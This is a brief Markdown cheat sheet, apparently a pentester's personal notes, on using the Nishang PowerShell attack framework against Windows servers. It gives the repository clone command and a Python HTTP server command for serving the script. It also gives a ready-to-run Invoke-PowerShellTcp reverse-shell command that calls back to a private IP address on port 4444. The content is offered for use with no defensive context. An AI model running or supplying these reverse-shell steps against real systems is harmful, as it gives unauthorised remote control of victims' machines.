## Goal
* For those servers with Powershell
* Link: https://github.com/samratashok/nishang
* git clone https://github.com/samratashok/nishang
* To open web server for download script: python -m SimpleHTTPServer 80

## Sample Usage
Invoke-PowerShellTcp
* cd nishang/Shells
* https://github.com/samratashok/nishang/blob/master/Shells/Invoke-PowerShellTcp.ps1
* Reverse shell: PS > Invoke-PowerShellTcp -Reverse -IPAddress 192.168.254.226 -Port 4444